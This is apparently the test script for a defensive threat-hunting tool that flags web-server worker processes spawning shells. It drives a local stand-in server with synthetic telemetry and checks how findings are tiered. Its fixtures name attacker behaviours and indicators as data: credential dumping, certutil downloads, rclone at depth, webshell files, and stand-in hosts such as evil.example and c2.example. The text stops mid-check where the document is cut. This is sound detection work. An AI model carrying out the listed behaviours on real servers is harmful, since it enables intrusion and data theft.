#!/usr/bin/env bash
# /threats-it: the behaviour hunt (support/scripts/hunt_behaviour.py) hunts what an attacker DOES. Its first pack,
# web-server-shell, is "a web server's worker process starts a shell" (IIS w3wp.exe, CVE-2026-142748 "NemesIIS").
# The script runs, unchanged, against the stand-in on 127.0.0.1 (tests/stand-in/), which answers each query with the
# rows a case needs (a "rows" rule). The rows are stacked, as the tenant stacks them: one row per chain on a site, with
# a count per kind of command. The stand-in cannot run KQL, so what the service would do is checked clause by clause on
# the saved query text, and everything Python works out from the rows is checked on what the script wrote:
#   the findings and their tiers (STOP AND VERIFY only on what is tied to the threat, ASK THE OWNER for what is new or
#   not compared, SEEN BEFORE never called clean), the rollup across servers, the sort, the check and rows_query of
#   each, the baseline (established only 7 days before the window), the sender (per first time, by hour bucket, a short
#   name shared by two servers kept apart, a proxy flagged, the URI only when it has the threat's shape, never the user
#   agent), files, network, before_window, copies from two workspaces (the larger, never the sum), the pattern, every
#   category regex on real command lines in both directions, nothing found, failed, partial and cut answers (never
#   "found nothing"), a workspace with no access (exit 4), steps that cannot run, refusals (exit 2, nothing written, no
#   feed name echoed), quoting of feed values, no command line in any row or file, and what_ran.py's rows.
set -euo pipefail
root="$(cd "$(dirname "$0")/.." && pwd)"; cd "$root"
TI="$root/support"
SI="$root/tests/stand-in"
py=""
trap '[ -n "$py" ] && kill "$py" 2>/dev/null; true' EXIT
trap 'exit 143' TERM INT HUP

python3 -I - "$TI" "$SI" <<'PY' &
import collections, datetime as dt, json, os, re, secrets, shutil, signal, subprocess, sys, tempfile, time
signal.signal(signal.SIGTERM, lambda *a: sys.exit(143))
TI, SI = sys.argv[1:3]
sys.path.insert(0, TI + "/scripts")
import hunt_behaviour as hb  # its patterns, to run the category tables and to find them in the emitted text (importing runs nothing)
tmp = tempfile.mkdtemp()
portf, scen = tmp + "/port", tmp + "/scenario.json"
open(scen, "w").write("[]")
srv = subprocess.Popen([sys.executable, "-I", SI + "/server.py", portf, scen])
bad, said = False, []
PACK = "web-server-shell"
START = "<!-- what ran: generated from the run's records, do not edit by hand -->"
END = "<!-- end of what ran -->"


def check(name, cond):
    global bad
    print(("ok   " if cond else "FAIL ") + name)
    bad |= not cond


# The columns each query summarises to, and a piece of text only that query holds (matched in the request body, which
# is JSON: no quote or backslash in these). worker_deep holds all of worker_chains' text, so run() puts its rules first.
CATS = "discovery bypass download encoded account dumping access persistence build webshell cleanup marker".split()
STACK = "DeviceId DeviceName AppPool WorkerSid Depth Grand Parent Child Folder Count First Last Accounts Hashes Hosts".split() + CATS + ["first_" + c for c in CATS]
DEEP = "Depth = RootDepth + 2"
COLS = {
    "tree_coverage": ("FileName in~ (WORKERS) or InitiatingProcessFileName in~ (WORKERS)", "DeviceId DeviceName Count First Last".split()),
    "worker_chains": ("Hosts=make_set_if(UrlHost, isnotempty(UrlHost), 10)", STACK),
    "worker_baseline": ("Before=count()", "DeviceId AppPool Grand Parent Child Folder Before First".split() + CATS),
    "worker_deep": (DEEP, STACK),
    "worker_files": ("NewFiles=countif", "DeviceId DeviceName Kind Dir Writer WriterDepth Before InWindow Files NewFiles Sample FirstIn Last".split()),
    "tree_files": ("WriterDepth = RootDepth + 1", "DeviceId DeviceName AppPool Kind Dir Writer WriterDepth InWindow Files Sample FirstIn Last".split()),
    "tree_network": ("let N = DeviceNetworkEvents", "DeviceId DeviceName AppPool Depth Process Folder RemoteIP Before Count First Last Actions Ports Hosts".split()),
    "worker_own_network": ("where First >= WINDOW", "DeviceId DeviceName Count First Last NewAddresses Addresses Hosts".split()),
    "request_shape": ("NoUserAgent=countif", "Computer sSiteName Count First Last Statuses Methods NoUserAgent MaxLength MaxTimeTaken Sample Sources".split()),
    "request_origin": ("SHELLS", "T Host Computer sSiteName Logged cIP csMethod Shape InFlight UriStart UriLength scStatus TimeTaken NoUserAgent".split()),
    "origin_elsewhere": ("where cIP in~", "Computer sSiteName cIP Count First Last Statuses Methods".split()),
}
PHASE1 = ["tree_coverage", "worker_chains", "worker_baseline", "worker_deep", "worker_files", "tree_files", "tree_network", "worker_own_network", "request_shape"]
FOLLOWUPS = ["request_origin", "origin_elsewhere"]
STEPS = ["tried", "got_in", "what_next", "files", "network", "sender", "pattern", "before_window", "coverage"]
STOP, ASK, SEEN = "STOP AND VERIFY", "ASK THE OWNER", "SEEN BEFORE"


def ans(step, *rows, ws="ws-a"):
    """A stand-in rule: this query, in this workspace, answers 200 with these rows."""
    marker, cols = COLS[step]
    return {"when": [f"cid-{ws}", marker], "columns": cols, "rows": [[r.get(c) for c in cols] for r in rows], "deep": step == "worker_deep"}


def fail(step, how=500, ws="ws-a"):
    return {"when": [f"cid-{ws}", COLS[step][0]], "deep": step == "worker_deep"} | ({"status": how} if isinstance(how, int) else {"mode": how})


ALL = {"DeviceProcessEvents": 5.0, "DeviceFileEvents": 5.0, "DeviceNetworkEvents": 5.0, "W3CIISLog": 5.0}
THREE = {"DeviceProcessEvents": 1, "DeviceFileEvents": 1, "DeviceNetworkEvents": 1}


def access(*wss, extra=None, days=730):
    a = {"licences": {"entra_p2": True}, "tenant": {"id": "t"}, "failed_queries": [], "workspaces_unreadable": [],
         "workspaces_with_security_tables": [{"name": n, "customerId": f"cid-{n}", "retentionInDays": days, "security_tables_mb_30d": t}
                                             for n, t in wss]}
    return a | (extra or {})


FULL = {"workers": ["w3wp.exe"], "request_regex": ["/windows/winsxs/[^?]*aspnet_webadmin", "/\\.{3,}/[^?]*\\.aspx"],
        "artefact_regex": ["\\\\windows\\\\temp\\\\o_[a-z0-9]{6}\\.txt$"], "command_markers": ["NEMESIIS", "echo RCE:"]}


def run(rules, acc, ioc, script="hunt_behaviour.py", args=None, raw=None):
    od = tempfile.mkdtemp(dir=tmp)
    json.dump(acc, open(od + "/access.json", "w"))
    iocp = od + "-ioc.json"
    open(iocp, "w").write(raw if raw is not None else json.dumps(ioc))
    # worker_deep's text holds worker_chains': its own rules first, then the fixture for it, then the rest
    json.dump([r for r in rules if r.get("deep")] + [{"when": [DEEP], "mode": "pass"}] + [r for r in rules if not r.get("deep")], open(scen, "w"))
    env = dict(os.environ, PATH=SI + os.pathsep + os.environ["PATH"])
    p = subprocess.run([sys.executable, "-I", SI + "/run.py", port, f"{TI}/scripts/{script}", *(args or [od, iocp])],
                       capture_output=True, text=True, env=env, timeout=300)
    said.append(p.stdout + p.stderr)
    return p.returncode, p.stdout + p.stderr, od


def js(od, name):
    try:
        return json.load(open(f"{od}/{name}"))
    except (OSError, ValueError):
        return None


def summary(od):
    return (js(od, "behaviour-summary.json") or {}).get("packs", {}).get(PACK, {})


def findings(od):
    return (js(od, f"behaviour_{PACK}_findings.json") or {}).get("result") or []


def query(od, ws, step):
    return ((js(od, f"behaviour_{PACK}_{ws}_{step}.json") or {}).get("request") or {}).get("query") or ""


def project(od):
    """A project folder whose newest tenant folder is this run."""
    proj = tempfile.mkdtemp(dir=tmp)
    shutil.copytree(od, proj + "/data/raw/tenant-2026-12-01")
    return proj


def what_ran(od):
    """what_ran.py's table for a project whose newest tenant folder is this run."""
    proj = project(od)
    open(proj + "/technical.md", "w").write(f"# T\n\n{START}\n{END}\n")
    subprocess.run([sys.executable, "-I", TI + "/scripts/what_ran.py", proj], capture_output=True, text=True)
    tech = open(proj + "/technical.md").read()
    body = tech[tech.index(START):tech.index(END)].splitlines()[3:]
    return {(c[0], c[1]): c[2] for c in ([x.strip() for x in re.split(r"(?<!\\)\|", r)[1:-1]] for r in body)}


W = "S-1-5-82-1111111111-2222222222-3333333333-4444444444"
T = lambda h=12, m=0, s=0, f="": f"2026-11-10T{h:02d}:{m:02d}:{s:02d}{f}Z"
T0, ESTAB = T(), "2026-10-02T00:00:00Z"
SYS = "c:\\windows\\system32"


def ch(dev, child, parent="w3wp.exe", grand="svchost.exe", depth=1, folder=SYS, pool=None, first=T0, count=1, name=None, sid=W, **k):
    """A worker_chains (or worker_deep) row: one chain on one site, stacked. A category given a count ran first at `first`."""
    r = {"DeviceId": dev, "DeviceName": name or dev + ".corp.example", "AppPool": "Pool-" + dev if pool is None else pool, "WorkerSid": sid, "Depth": depth,
         "Grand": grand, "Parent": parent, "Child": child, "Folder": folder, "Count": count, "First": first, "Last": first,
         "Accounts": [sid], "Hashes": ["ab" * 32], "Hosts": []} | {c: 0 for c in CATS} | {"first_" + c: None for c in CATS}
    for c, v in k.items():
        r |= {c: v, "first_" + c: first if v else None} if c in CATS else {c: v}
    return r


def bl(dev, child, before, parent="w3wp.exe", grand="svchost.exe", folder=SYS, first=ESTAB, pool=None, **cats):
    """A worker_baseline row: the chain ran `before` times on that site (app pool) before the window, first at `first`."""
    return {"DeviceId": dev, "AppPool": "Pool-" + dev if pool is None else pool, "Grand": grand, "Parent": parent, "Child": child, "Folder": folder, "Before": before, "First": first} | cats


def cov(dev, first="2026-10-01T00:00:00Z"):
    return {"DeviceId": dev, "DeviceName": dev + ".corp.example", "Count": 10, "First": first, "Last": T0}


def ro(host, t, shape=True, cip="185.220.101.4", logged=None, took=100, computer=None, inflight=None):
    """A request_origin row: a request on that server, in flight at t (with no InFlight, one request)."""
    return {"T": t, "Host": host, "Computer": computer or host + ".corp.example", "sSiteName": "W3SVC1", "Logged": logged or t, "cIP": cip,
            "csMethod": "POST", "Shape": shape, "UriStart": "/windows/winsxs/x/aspnet_webadmin" if shape else "/default.aspx", "UriLength": 60,
            "scStatus": "200", "TimeTaken": took, "NoUserAgent": True, "InFlight": inflight}


def wfr(dev, kind, d, writer="w3wp.exe", depth=0, before=0, inw=1, new=1, first=T0):
    return {"DeviceId": dev, "DeviceName": dev + ".corp.example", "Kind": kind, "Dir": d, "Writer": writer, "WriterDepth": depth, "Before": before,
            "InWindow": inw, "Files": max(new, 1), "NewFiles": new, "Sample": ["a.aspx"] if new else [], "FirstIn": first if inw else None,
            "Last": first if inw else "2026-10-20T00:00:00Z"}


def fnd(fs, **k):
    """The findings whose fields hold these values; a device id names one of its servers."""
    dev = k.pop("dev", None)
    return [f for f in fs if all(f.get(a) == v for a, v in k.items()) and (dev is None or dev in [s["device_id"] for s in f["servers"]])]


CHECK_MARKER = ("Read the command in the tenant. Rule out request text passed into one of the application's own commands, such as a URL "
                "or a title in a helper's arguments.")
CHECK_DUMPING = ("Read the command in the tenant. Rule out a security or diagnostics tool the application runs itself, and request text passed "
                 "into one of the application's own commands, such as a title or a search word in a helper's arguments.")
CHECK_REQUEST = ("Read the command and the request in the tenant. Rule out a release, inside the window or in the days before it, whose program first "
                 "ran as a scanner's request woke the site, and request text passed into a helper's arguments.")
URLHOST = r"""https?://((?:\[[0-9a-f:.]+\]|[a-z0-9._-]+)(?::[0-9]+)?)(?:[^a-z0-9._:@\s"'-][^\s"'@]*)?(?:[\s"']|$)"""
RHOST = r"""^(?:[a-z][a-z0-9+.-]*://)?(\[[0-9a-f:.]+\]|[a-z0-9._-]+)(?::[0-9]+)?(?:[/?#][^@]*)?$"""
CHECK_SEEN_FILE = ("The same writer wrote files of these names here before the window. A changed file reads the same as a routine one: the "
                   "owner's answer is still needed before a server is called not compromised.")
CHECK_SEEN_NETWORK = ("It reached these addresses before the window too. That is not proof they are the application's own: the owner's answer is "
                      "still needed before a server is called not compromised.")
CHECK_SEEN = ("It ran here before the window in the same way. That is not proof it is the application's own: the owner's answer is still "
              "needed before a server is called not compromised.")

try:
    for _ in range(100):
        if os.path.exists(portf) and open(portf).read().strip():
            break
        time.sleep(0.1)
    port = open(portf).read().strip()

    # ---- 1. the reviewers' cases, in one run with every table and a second workspace holding copies --------------------
    devs = [f"s{n}" for n in range(1, 13)] + [f"s{n}" for n in range(15, 29)]
    R = [
        ans("tree_coverage", *[cov(d) for d in devs if d != "s17"], cov("s13") | {"DeviceName": "web05.a.corp.example"},
            cov("s14") | {"DeviceName": "web05.b.corp.example"}, cov("s17", first="2026-10-27T00:00:00Z")),
        ans("worker_chains",
            # a new chain under the compiler, its discovery first run while the threat's request was in flight
            ch("s1", "cmd.exe", parent="vbc.exe", grand="w3wp.exe", depth=2, discovery=1),
            # the same, but the request was in flight only at another chain's first run
            ch("s2", "cmd.exe", parent="vbc.exe", grand="w3wp.exe", depth=2, discovery=1),
            ch("s2", "notepad.exe", first=T(12, 5)),
            # the application's established cmd.exe chain runs whoami for the first time, without and with the request
            # (s4's chain first ran an hour before its first discovery: the request is looked up at the discovery's time)
            ch("s3", "cmd.exe", discovery=1), ch("s4", "cmd.exe", first=T(11), discovery=1, name="S4.Corp.Example", first_discovery=T0),
            # the threat's marker and credential dumping on established chains that also held them before
            ch("s5", "cmd.exe", marker=1, sid="S-1-5-18"), ch("s6", "cmd.exe", dumping=1, Accounts=[W, "S-1-5-18"]),
            # a chain that first ran 3 days before the window; a proxy's request was the only one in flight
            ch("s7", "pdfgen.exe", folder="c:\\app\\bin", first=T(9)),
            # half a second later on the same site, a chain seen before: no part of the site's pattern
            ch("s7", "cmd.exe", first=T(9, 0, 0, ".5")),
            # rclone.exe at depth 3 under the application's established chain (in worker_deep, below)
            ch("s8", "cmd.exe"), ch("s8", "powershell.exe", parent="cmd.exe", grand="w3wp.exe", depth=2),
            # established, nothing new (a copy with a smaller count is in ws-b)
            ch("s9", "cmd.exe", count=5, Hosts=["seen.example"]),
            # a new download, later than s7's new program: still sorted before it
            ch("s10", "certutil.exe", folder=SYS, first=T(14), download=1, Hosts=["evil.example:8080"]),
            # three first runs on one site inside a second, and two minutes apart
            *[ch("s11", f"a{n}.exe", folder="c:\\app", first=T(12, 0, 0, f)) for n, f in enumerate((".1", ".4", ".7"))],
            ch("s12", "b.exe", folder="c:\\app", first=T(12)), ch("s12", "b2.exe", folder="c:\\app", first=T(12, 2)),
            # two servers sharing the short name web05
            ch("s13", "x.exe", folder="c:\\app", name="web05.a.corp.example"), ch("s14", "x.exe", folder="c:\\app", name="web05.b.corp.example"),
            # wkhtmltopdf.exe from C:\Windows\Temp, where the application's own runs from C:\Tools
            ch("s15", "wkhtmltopdf.exe", folder="c:\\windows\\temp"),
            # worker logs from only 5 days before the window: no baseline, though the chain ran before
            ch("s17", "cmd.exe"),
            # a chain that first ran exactly 7 days before the window is established
            ch("s18", "cmd.exe"),
            # one unshaped row standing for two requests in flight; a shaped request logged ten minutes away
            ch("s19", "pdfgen.exe", folder="c:\\app\\bin"), ch("s20", "pdfgen.exe", folder="c:\\app\\bin"),
            # a download an hour earlier than s10's, listed after it
            ch("s21", "certutil.exe", folder=SYS, first=T(13), download=1),
            # a baseline row with no first time; a chain that first ran one day before the window
            ch("s22", "cmd.exe"), ch("s24", "cmd.exe", discovery=1),
            # one server, two sites: the Admin site's cmd.exe ran discovery 300 times before the window; the Shop site's cmd.exe
            # runs it first in the window, the threat's request in flight
            ch("s25", "cmd.exe", pool="Shop", discovery=1),
            # a worker with no app pool name: compared with the same blank pool only
            ch("s26", "cmd.exe", pool=""), ch("s27", "cmd.exe", pool=""),
            # two first runs 45 minutes apart
            ch("s28", "b.exe", folder="c:\\app", first=T(12)), ch("s28", "b2.exe", folder="c:\\app", first=T(12, 45))),
        ans("worker_chains", ch("s9", "cmd.exe", count=1, Hosts=["seen.example"]), ws="ws-b"),
        ans("worker_deep", ch("s8", "rclone.exe", parent="powershell.exe", grand="cmd.exe", depth=3, folder="c:\\programdata", first=T(12, 1))),
        ans("worker_baseline", *[bl(d, "cmd.exe", 500) for d in ("s3", "s4", "s8", "s9")], bl("s5", "cmd.exe", 500, marker=2),
            bl("s6", "cmd.exe", 500, dumping=1), bl("s7", "pdfgen.exe", 40, folder="c:\\app\\bin", first="2026-10-29T00:00:00Z"),
            bl("s8", "powershell.exe", 500, parent="cmd.exe", grand="w3wp.exe"), bl("s15", "wkhtmltopdf.exe", 300, folder="c:\\tools"),
            *[bl(d, "cmd.exe", 500) for d in ("s7", "s17")], bl("s18", "cmd.exe", 500, first="2026-10-25T00:00:00Z"),
            bl("s22", "cmd.exe", 500, first=None), bl("s24", "cmd.exe", 500, first="2026-10-31T00:00:00Z"),
            bl("s25", "cmd.exe", 300, pool="Admin", discovery=300), bl("s26", "cmd.exe", 500, pool=""), bl("s27", "cmd.exe", 500, pool="Admin")),
        ans("worker_baseline", bl("s3", "cmd.exe", 300), ws="ws-b"),
        ans("worker_files", wfr("s1", "named by the threat", "c:\\windows\\temp", writer="cmd.exe", depth=1),
            wfr("s9", "named by the threat", "c:\\windows\\temp", before=2, inw=0, new=0),
            wfr("s16", "named by the threat", "c:\\windows\\temp", before=2, inw=1, new=0),
            wfr("s3", "web script", "c:\\inetpub\\wwwroot\\uploads"),
            wfr("s3", "web script", "c:\\inetpub\\wwwroot\\news", before=40, inw=3, new=3),
            # pages it had written before, rewritten; pages written only before the window
            wfr("s3", "web script", "c:\\inetpub\\wwwroot\\cms", before=40, inw=3, new=0),
            wfr("s3", "web script", "c:\\inetpub\\wwwroot\\old", before=5, inw=0, new=0)),
        ans("tree_files", {"DeviceId": "s8", "DeviceName": "s8.corp.example", "AppPool": "Pool-s8", "Kind": "web script", "Dir": "c:\\inetpub\\wwwroot",
                           "Writer": "powershell.exe", "WriterDepth": 2, "InWindow": 1, "Files": 1, "Sample": ["x.ashx"], "FirstIn": T0, "Last": T0}),
        ans("tree_network",
            # the established program: one address it reached before the window too, one it never reached before
            {"DeviceId": "s3", "DeviceName": "s3.corp.example", "AppPool": "Pool-s3", "Depth": 1, "Process": "cmd.exe", "Folder": SYS,
             "RemoteIP": "91.92.240.1", "Before": 5, "Count": 2, "First": T0, "Last": T0, "Hosts": ["known.example"]},
            {"DeviceId": "s3", "DeviceName": "s3.corp.example", "AppPool": "Pool-s3", "Depth": 1, "Process": "cmd.exe", "Folder": SYS,
             "RemoteIP": "91.92.240.5", "Before": 0, "Count": 1, "First": T(12, 3), "Last": T(12, 3), "Hosts": ["fresh.example"]},
            # cmd.exe is established on s25's Admin site, not on its Shop site
            {"DeviceId": "s25", "DeviceName": "s25.corp.example", "AppPool": "Shop", "Depth": 1, "Process": "cmd.exe", "Folder": SYS,
             "RemoteIP": "91.92.240.6", "Before": 0, "Count": 1, "First": T0, "Last": T0, "Hosts": []},
            {"DeviceId": "s3", "DeviceName": "s3.corp.example", "AppPool": "Pool-s3", "Depth": 1, "Process": "cmd.exe", "Folder": "c:\\temp",
             "RemoteIP": "91.92.240.2", "Count": 1, "First": T0, "Last": T0, "Hosts": ["drop.example"]},
            # the established program, at depth 3: never known there
            {"DeviceId": "s3", "DeviceName": "s3.corp.example", "AppPool": "Pool-s3", "Depth": 3, "Process": "cmd.exe", "Folder": SYS,
             "RemoteIP": "91.92.240.4", "Count": 1, "First": T0, "Last": T0, "Hosts": []},
            # the program that first ran 3 days before the window is not established: its connection is asked about
            {"DeviceId": "s7", "DeviceName": "s7.corp.example", "AppPool": "Pool-s7", "Depth": 1, "Process": "pdfgen.exe", "Folder": "c:\\app\\bin",
             "RemoteIP": "91.92.240.3", "Count": 1, "First": T(9), "Last": T(9), "Hosts": []}),
        ans("worker_own_network", {"DeviceId": "s5", "DeviceName": "s5.corp.example", "Count": 3, "First": T0, "Last": T0, "NewAddresses": 1,
                                   "Addresses": ["45.137.21.9"], "Hosts": ["c2.example"]}),
        ans("request_shape", {"Computer": "s1.corp.example", "sSiteName": "W3SVC1", "Count": 2, "Sources": 3},
            {"Computer": "s2.corp.example", "sSiteName": "W3SVC1", "Count": 1, "Sources": 1}),
        ans("request_origin", ro("s1", T0), ro("s2", T(12, 5), cip="185.220.101.5"), ro("s4", T0, cip="185.220.101.6"), ro("s5", T0, cip="185.220.101.7"),
            ro("s19", T0, shape=False, cip="185.220.101.9", inflight=2), ro("s25", T0, cip="185.220.101.11"), ro("s20", T0, logged=T(12, 10), cip="185.220.101.10"),
            ro("s7", T(9), shape=False, cip="10.0.0.5", logged=T(9, 0, 1), took=None), ro("web05", T0, cip="185.220.101.8", computer="web05.a.corp.example")),
        ans("origin_elsewhere", {"Computer": "web03.corp.example", "cIP": "185.220.101.4", "Count": 5}),
    ]
    rc, out, od = run(R, access(("ws-a", ALL), ("ws-b", ALL)), {"name": "t", "window_start": "2026-11-01", "behaviours": {PACK: FULL}})
    R_od, R_out = od, out
    s, fs = summary(od), findings(od)
    check("reviewers: exits 0, no traceback", rc == 0 and "Traceback" not in out)
    one = lambda **k: (fnd(fs, **k) or [{}])[0]
    sv = lambda f: (f.get("servers") or [{}])[0]
    f1 = one(dev="s1", subject="process")
    check("a new chain w3wp > vbc.exe > cmd.exe running discovery, the threat's request in flight at its first run: STOP AND VERIFY",
          f1.get("tier") == STOP and f1.get("kinds") == ["request at first run", "discovery", "new program"])
    check("the same, the request in flight only at another chain's first run: ASK THE OWNER",
          one(dev="s2", child="cmd.exe").get("tier") == ASK and one(dev="s2", child="notepad.exe").get("tier") == STOP)
    f3, f4 = one(dev="s3", subject="process"), one(dev="s4", subject="process")
    check("the application's established cmd.exe runs whoami for the first time: ASK, discovery",
          f3.get("tier") == ASK and f3.get("kinds") == ["discovery"] and any("never ran one before the window" in w for w in f3.get("what", [])))
    check("the same with the threat's request in flight at its first discovery: STOP", f4.get("tier") == STOP and f4.get("kinds") == ["request at first run", "discovery"])
    f5, f6 = one(dev="s5", subject="process"), one(dev="s6", subject="process")
    check("the threat's marker on an established chain: STOP, saying it also ran before the window",
          f5.get("tier") == STOP and f5.get("kinds") == ["marker"]
          and f5.get("what") == ["the threat's marker is in its commands; this chain ran it 2 times before the window: the attack may have begun before window_start"])
    check("the marker's check names the innocent reading: request text passed into the application's own command", f5.get("check") == CHECK_MARKER)
    check("credential dumping on an established chain: STOP, with its own check", f6.get("tier") == STOP and f6.get("kinds") == ["credential dumping"]
          and f6.get("check") == CHECK_DUMPING)
    check("the threat's request at a first run: its check names a release woken by a scanner, and request text in a helper's arguments",
          f1.get("check") == CHECK_REQUEST)
    check("the marker's first run with the threat's request in flight, on a chain that ran the marker before: nothing new, no request at first run",
          f5.get("kinds") == ["marker"] and (f5.get("servers") or [{}])[0].get("sender", {}).get("by") == "request shape")
    check("a new chain's command: 'the chain itself is new'", "a discovery command, new on this site: the chain itself is new" in f1.get("what", []))
    f7 = one(dev="s7", subject="process")
    check("a chain that first ran 3 days before the window: new program, ASK, saying 3 days",
          f7.get("tier") == ASK and f7.get("kinds") == ["new program"] and "first ran 3 days before the window" in " ".join(f7.get("what", [])))
    f8 = one(dev="s8", child="rclone.exe")
    check("rclone.exe at depth 3 under an established chain: ASK, not compared, never SEEN BEFORE",
          f8.get("tier") == ASK and f8.get("kinds") == ["not compared"] and f8.get("depth") == 3 and "at depth 3" in f8["what"][0])
    f9 = one(dev="s9", subject="process")
    check("an established chain with nothing new: SEEN BEFORE, with its check", f9.get("tier") == SEEN and f9.get("kinds") == [] and f9.get("check") == CHECK_SEEN)
    check("two copies of a chain from two workspaces: the larger count, never the sum", [x["count"] for x in f9.get("servers", [])] == [5])
    check("two copies of a baseline row: the larger, never the sum", f3.get("servers", [{}])[0].get("before", {}).get("program") == 500)
    check("the ask names the program and the folder, and asks about a kind of command only when there is one", f7.get("check") ==
          "Ask the application's owner: does this application start pdfgen.exe from c:\\app\\bin? Their no makes it a real indicator."
          and f3.get("check") == "Ask the application's owner: does this application start cmd.exe from c:\\windows\\system32, and run this kind of "
          "command? Their no makes it a real indicator.")
    # the baseline: 7 days of worker telemetry, a chain established 7 days or more before the window
    f17, f18, f22, f24 = (one(dev=d, subject="process") for d in ("s17", "s18", "s22", "s24"))
    check("baseline: a server whose worker logs start 5 days before the window has none, and says so",
          f17.get("tier") == ASK and f17.get("kinds") == ["not compared"]
          and sv(f17).get("baseline") == "none: this server's worker logs start 5 days before the window (at least 7 needed)")
    check("baseline: a chain that first ran exactly 7 days before the window is established", f18.get("tier") == SEEN and f18.get("kinds") == [])
    check("baseline: a baseline row with no first time is not established", f22.get("tier") == ASK and f22.get("kinds") == ["new program"])
    check("a chain that first ran one day before the window: '1 day', and said instead of 'the chain itself is new'",
          f24.get("kinds") == ["discovery", "new program"] and "a discovery command, new on this site: the chain first ran 1 day before the window (under 7)" in f24.get("what", [])
          and any("first ran 1 day before the window (under 7)" in w for w in f24.get("what", [])) and not any("1 days" in w for f in fs for w in f["what"]))
    f25 = one(dev="s25", subject="process")
    check("site: the Shop site's first discovery is new on its site, though the Admin site's cmd.exe ran 300 before: STOP with the request",
          f25.get("tier") == STOP and f25.get("kinds") == ["request at first run", "discovery", "new program"]
          and "a discovery command, new on this site: the chain itself is new" in f25.get("what", []))
    check("site: the Shop site's server record shows none of the Admin site's counts", sv(f25).get("before") == {"program": 0, "first": None, "discovery": 0})
    check("site: a blank app pool is compared with a blank app pool", one(dev="s26", subject="process").get("tier") == SEEN)
    check("site: a blank app pool is not compared with a named one", one(dev="s27", subject="process").get("kinds") == ["new program"])
    check("site: the texts about what ran before say this site", not any("this server before" in w or "on this server:" in w for f in fs for w in f["what"]))
    # sort: STOP, then ASK, then SEEN BEFORE; inside ASK the best kind first
    tiers = [f["tier"] for f in fs]
    check("sort: every STOP AND VERIFY before every ASK THE OWNER before every SEEN BEFORE", tiers == sorted(tiers, key=[STOP, ASK, SEEN].index) and set(tiers) == {STOP, ASK, SEEN})
    ids = [f["id"] for f in fs]
    check("ids are F001 onwards in the sorted order", ids == [f"F{i:03d}" for i in range(1, len(fs) + 1)])
    check("sort: inside ASK, a download before a new program, though it ran later",
          fs.index(one(dev="s10", subject="process")) < fs.index(f7) if f7 and one(dev="s10", subject="process") else False)
    check("sort: inside STOP, the marker first", fs[0].get("kinds", [None])[0] == "marker")
    f10, f21 = one(dev="s10", subject="process"), one(dev="s21", subject="process")
    check("sort: the same tier and kind, the earliest first", f10 and f21 and fs.index(f21) < fs.index(f10))
    # sender
    snd = lambda f: (f.get("servers") or [{}])[0].get("sender") or {}
    check("sender: the shaped request, its URI start kept", snd(f1).get("by") == "request shape" and [q.get("cIP") for q in snd(f1)["requests"]] == ["185.220.101.4"]
          and snd(f1)["requests"][0].get("uri_start") == "/windows/winsxs/x/aspnet_webadmin")
    s7 = snd(f7)
    check("sender: one row standing for two requests in flight is not the only one",
          snd(one(dev="s19", subject="process")).get("by") == "not identified (2 in flight)" and snd(one(dev="s19", subject="process")).get("requests") == [])
    check("sender: a shaped request logged ten minutes from the first run was not in flight",
          snd(one(dev="s20", subject="process")).get("by") == "not identified (0 in flight)" and one(dev="s20", subject="process").get("tier") == ASK)
    check("sender: a proxy's request, the only one in flight (a null TimeTaken is 0): flagged, with no URI",
          s7.get("by") == "the only request in flight" and s7["requests"][0].get("proxy") is True and "note" in s7["requests"][0]
          and "uri_start" not in s7["requests"][0] if s7.get("requests") else False)
    f13, f14 = one(dev="s13", subject="process"), one(dev="s14", subject="process")
    check("sender: web05.a's request is web05.a's: STOP", f13.get("tier") == STOP and snd(f13).get("by") == "request shape")
    check("sender: web05.b shares the short name and not the request", f14.get("tier") == ASK and snd(f14).get("by") == "not identified (0 in flight)")
    check("sender: a chain seen before is not looked up", snd(f9).get("by") == "not looked up")
    check("sender: no user agent in any finding", not re.search(r'"(?:cs)?user_?agent"', json.dumps(fs), re.I))
    # pattern, account
    pat = lambda dev: one(dev=dev, subject="process").get("servers", [{}])[0].get("pattern")
    check("pattern: three first runs inside a second are automated", pat("s11") == "automated")
    check("pattern: two minutes apart is hands-on", pat("s12") == "hands-on")
    check("pattern: 45 minutes apart is unclear", pat("s28") == "unclear")
    check("pattern: one first run is one first run, a chain seen before on the same site no part of it", pat("s7") == "one first run")
    check("pattern: a site with only chains seen before has none", pat("s9") is None)
    check("pattern: three kinds that first ran at one moment are one first run", pat("s1") == "one first run")
    check("account: an app pool identity is not privileged", sv(f3).get("account") == "app pool identity" and sv(f3).get("worker_privileged") is False)
    check("account: a SYSTEM worker is privileged", sv(f5).get("account") == "SYSTEM" and sv(f5).get("worker_privileged") is True)
    check("account: another SID among the chain's accounts is an account change", sv(f6).get("account_changed") is True and sv(f3).get("account_changed") is False)
    # files
    ff = lambda **k: fnd(fs, subject="file", **k)
    check("files: the file the threat names, written in the window: STOP", [f["tier"] for f in ff(kinds=["named file"], dev="s1")] == [STOP]
          and ff(kinds=["named file"], dev="s1")[0]["check"] == "Read the file's events in the tenant. Rule out an application or tool of ours that writes files of that name.")
    check("files: the file the threat names written only before the window makes no finding", not ff(dev="s9"))
    check("files: the file the threat names, written in the window and before it: STOP, saying the attack may be older",
          [f["tier"] for f in ff(dev="s16")] == [STOP] and "2 times before the window: the attack may have begun before window_start" in ff(dev="s16")[0]["what"][0])
    f15 = one(dev="s15", subject="process")
    check("a program from another folder than the application's established one is a new program",
          f15.get("tier") == ASK and f15.get("kinds") == ["new program"] and f15.get("folder") == "c:\\windows\\temp")
    check("files: a web script in a folder that writer never wrote one into before: ASK",
          [f["tier"] for f in ff(dir="c:\\inetpub\\wwwroot\\uploads")] == [ASK]
          and ff(dir="c:\\inetpub\\wwwroot\\uploads")[0]["check"] == "Ask the application's owner: does w3wp.exe write this kind of file into c:\\inetpub\\wwwroot\\uploads?")
    check("files: the new names say so, and a folder never written into says that too",
          ff(dir="c:\\inetpub\\wwwroot\\uploads")[0]["what"] == ["w3wp.exe wrote 1 new web script file(s) into this folder: names it never wrote "
                                                              "before the window, a folder it never wrote that kind into before"]
          if ff(dir="c:\\inetpub\\wwwroot\\uploads") else False)
    news = ff(dir="c:\\inetpub\\wwwroot\\news")
    check("files: new names in a folder the writer wrote that kind into before: ASK, with the names on the server",
          [(f["tier"], f["what"]) for f in news] == [(ASK, ["w3wp.exe wrote 3 new web script file(s) into this folder: names it never wrote before the window"])]
          and sv(news[0]).get("sample") == ["a.aspx"] if news else False)
    cms = ff(dir="c:\\inetpub\\wwwroot\\cms")
    check("files: only names written before, rewritten: SEEN BEFORE, saying a changed file reads the same",
